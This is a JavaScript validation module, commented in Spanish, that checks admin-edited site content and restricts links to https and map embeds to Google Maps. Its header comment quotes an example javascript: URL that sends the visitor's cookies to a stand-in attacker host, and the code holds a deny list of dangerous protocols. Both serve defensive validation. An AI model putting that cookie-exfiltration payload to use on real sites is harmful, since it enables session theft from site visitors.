/**
 * siteContentValidator.js — revisa los textos editables antes de guardarlos.
 *
 * El punto delicado de esta etapa son las URLs. El panel deja escribir
 * direcciones que después el sitio pone en un href o en el src de un iframe.
 * Si no se controla el protocolo, una dirección como
 *
 *     javascript:fetch('https://malo.com?c='+document.cookie)
 *
 * se convierte en código que se ejecuta cuando alguien hace clic. Por eso acá
 * solo pasa https, y para el mapa embebido solo google.com/maps/embed.
 *
 * Los textos comunes NO se filtran ni se "limpian": se guardan tal cual y se
 * escapan al mostrarlos (App.escape en el frontend). Filtrar en la entrada es
 * frágil —siempre aparece una forma nueva de escribir <script>— y además
 * rompería textos legítimos con < o &.
 */

const { badRequest } = require('../utils/httpError');
const { cleanText, isValidEmail } = require('../utils/validators');

const MAX_LENGTHS = {
  text: 200,
  textarea: 4000,
  url: 600,
  email: 120,
  phone: 40
};

// Protocolos que jamás pueden aparecer en un enlace del sitio.
const PROTOCOLOS_PROHIBIDOS = [
  'javascript:', 'data:', 'file:', 'vbscript:', 'blob:', 'about:'
];

const PHONE_PATTERN = /^[\d\s+()\-.]{6,40}$/;

/* -------------------------------------------------------------------------
   URLs
   ------------------------------------------------------------------------- */

/**
 * ¿Es una dirección web segura?
 *
 * Solo https. Se descarta http porque el sitio va a servirse por https y un
 * enlace inseguro dispara avisos del navegador; y se descarta todo lo demás
 * porque no hay ningún motivo legítimo para que un enlace de un centro
 * cultural use file: o javascript:.
 */
function checkUrl(valor) {
  const texto = String(valor).trim();
  const enMinusculas = texto.toLowerCase();

  // Primero la lista negra explícita: es más clara al explicar el error.
  for (const prohibido of PROTOCOLOS_PROHIBIDOS) {
    if (enMinusculas.startsWith(prohibido)) {
      return `No se permiten direcciones "${prohibido}". Usá una que empiece con https://`;
    }
  }

  // Rutas locales o relativas: tampoco.
  if (texto.startsWith('/') || texto.startsWith('.') || texto.startsWith('\\')) {
    return 'Tiene que ser una dirección completa que empiece con https://';
  }

  let url;
  try {
    url = new URL(texto);
  } catch {
    return 'Esa dirección no es válida. Tiene que empezar con https://';
  }

  if (url.protocol !== 'https:') {
    return `Solo se aceptan direcciones https. Recibimos "${url.protocol}"`;
  }

  if (!url.hostname || !url.hostname.includes('.')) {
    return 'La dirección no tiene un dominio válido.';
  }

  return null;
}

/**
 * El mapa embebido es un caso aparte.
 *
 * Su valor termina en el src de un <iframe>, o sea: una página entera de
 * otro sitio metida adentro del nuestro. Aceptar cualquier dirección sería
 * dejar que el administrador —o alguien que le robe la sesión— incruste lo
 * que quiera. Por eso se acepta una sola cosa: el embed de Google Maps.
 */
function checkMapsEmbed(valor) {
  const problema = checkUrl(valor);
  if (problema) return problema;

  const url = new URL(String(valor).trim());
  const dominioOk = url.hostname === 'google.com'
    || url.hostname.endsWith('.google.com');
  const rutaOk = url.pathname.startsWith('/maps/embed');

  if (!dominioOk || !rutaOk) {
    return 'Solo se acepta el mapa incrustado de Google Maps '
      + '(una dirección de google.com/maps/embed). En Google Maps: Compartir > Insertar un mapa.';
  }

  return null;
}

/* -------------------------------------------------------------------------
   Un campo
   ------------------------------------------------------------------------- */

/**
 * Revisa un valor según el tipo del campo.
 * @returns {string|null} el mensaje de error, o null si está bien
 */
function checkValue(key, tipo, valor) {
  const texto = String(valor === null || valor === undefined ? '' : valor);

  // Vacío siempre es válido: significa "no mostrar este dato". El frontend
  // esconde la sección o usa su texto de respaldo.
  if (!texto.trim()) return null;

  const max = MAX_LENGTHS[tipo] || 500;
  if (texto.length > max) {
    return `Es demasiado largo: ${texto.length} caracteres, el máximo es ${max}.`;
  }

  // Los saltos de línea solo tienen sentido en los textos largos.
  if (tipo !== 'textarea' && /[\r\n]/.test(texto)) {
    return 'Este campo tiene que ser una sola línea.';
  }

  switch (tipo) {
    case 'url':
      return key === 'maps_embed_url' ? checkMapsEmbed(texto) : checkUrl(texto);

    case 'email':
      return isValidEmail(texto)
        ? null
        : 'Ese correo no parece válido. Revisá que tenga @ y un dominio.';

    case 'phone':
      return PHONE_PATTERN.test(texto)
        ? null
        : 'El teléfono solo puede tener números, espacios y los signos + ( ) -';

    default:
      return null;
  }
}

/**
 * Limpia el valor antes de guardarlo.
 * Recorta espacios de los dos extremos y normaliza los saltos de línea.
 */
function cleanValue(tipo, valor) {
  const texto = String(valor === null || valor === undefined ? '' : valor);
  if (tipo === 'textarea') {
    // \r\n de Windows -> \n, y como mucho dos saltos seguidos.
    return texto.replace(/\r\n/g, '\n').replace(/\n{3,}/g, '\n\n').trim();
  }
  return texto.trim();
}

/* -------------------------------------------------------------------------
   Cuerpos de los pedidos
   ------------------------------------------------------------------------- */

/**
 * Revisa el cuerpo de PUT /api/admin/site-content (varios campos a la vez).
 *
 * Espera { items: [ { key, value, isPublished } ] }.
 *
 * @param {object} body
 * @param {Array<{key:string,type:string}>} clavesConocidas las que existen en la base
 */
function parseBulkBody(body = {}, clavesConocidas = []) {
  const items = body.items;

  if (!Array.isArray(items) || items.length === 0) {
    throw badRequest('No mandaste ningún campo para guardar.', {
      code: 'VALIDATION_ERROR', details: { items: 'Se espera una lista "items" con al menos un campo.' }
    });
  }

  if (items.length > 100) {
    throw badRequest('Demasiados campos en un solo pedido.', { code: 'TOO_MANY_ITEMS' });
  }

  const tipoPorClave = new Map(clavesConocidas.map((c) => [c.key, c.type]));
  const errors = {};
  const limpios = [];
  const vistas = new Set();

  for (const item of items) {
    const key = cleanText(item && item.key, 80);

    if (!key) {
      errors._general = 'Hay un campo sin identificador.';
      continue;
    }

    // Clave desconocida = alguien está inventando. No se crean claves por API.
    if (!tipoPorClave.has(key)) {
      errors[key] = `El campo "${key}" no existe.`;
      continue;
    }

    if (vistas.has(key)) {
      errors[key] = 'El campo vino repetido en el mismo pedido.';
      continue;
    }
    vistas.add(key);

    const tipo = tipoPorClave.get(key);
    const valor = cleanValue(tipo, item.value);
    const problema = checkValue(key, tipo, valor);

    if (problema) {
      errors[key] = problema;
      continue;
    }

    limpios.push({
      key,
      value: valor,
      // Si no viene, se publica. Es lo que espera alguien que solo edita texto.
      isPublished: item.isPublished === undefined ? true : Boolean(item.isPublished)
    });
  }

  if (Object.keys(errors).length > 0) {
    throw badRequest('Revisá los campos marcados.', { code: 'VALIDATION_ERROR', details: errors });
  }

  return limpios;
}

/** Revisa el cuerpo de PATCH /api/admin/site-content/:key (un solo campo). */
function parseSingleBody(key, tipo, body = {}) {
  const datos = {};
  const errors = {};

  if (body.value !== undefined) {
    const valor = cleanValue(tipo, body.value);
    const problema = checkValue(key, tipo, valor);
    if (problema) errors[key] = problema;
    else datos.value = valor;
  }

  if (body.isPublished !== undefined) {
    if (typeof body.isPublished !== 'boolean') {
      errors.isPublished = 'Tiene que ser verdadero o falso.';
    } else {
      datos.isPublished = body.isPublished;
    }
  }

  if (Object.keys(errors).length > 0) {
    throw badRequest('Revisá los datos enviados.', { code: 'VALIDATION_ERROR', details: errors });
  }

  if (Object.keys(datos).length === 0) {
    throw badRequest('No mandaste nada para cambiar.', { code: 'NOTHING_TO_UPDATE' });
  }

  return datos;
}

/** Revisa que la clave de la URL tenga forma de clave. */
function parseKeyParam(valor) {
  const key = cleanText(valor, 80);
  if (!key || !/^[a-z0-9_]+$/.test(key)) {
    throw badRequest('El identificador del contenido no es válido.', { code: 'INVALID_KEY' });
  }
  return key;
}

module.exports = {
  parseBulkBody,
  parseSingleBody,
  parseKeyParam,
  checkValue,
  cleanValue,
  checkUrl,
  checkMapsEmbed,
  MAX_LENGTHS
};
